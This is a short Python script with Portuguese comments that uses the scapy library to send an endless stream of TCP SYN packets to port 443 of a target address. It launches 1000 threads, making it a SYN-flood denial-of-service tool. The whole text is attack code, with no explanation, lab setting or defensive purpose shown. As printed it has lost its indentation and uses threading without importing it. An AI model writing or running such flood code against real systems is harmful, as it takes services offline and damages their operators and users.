from scapy.all import *
ip_alvo = "192.168.1.100" # IP do alvo
porta = 443

def ataque():
while True:
pacote = IP(dst=ip_alvo)/TCP(dport=porta, flags="S")
send(pacote, verbose=0)

for i in range(1000):
threading.Thread(target=ataque).start()
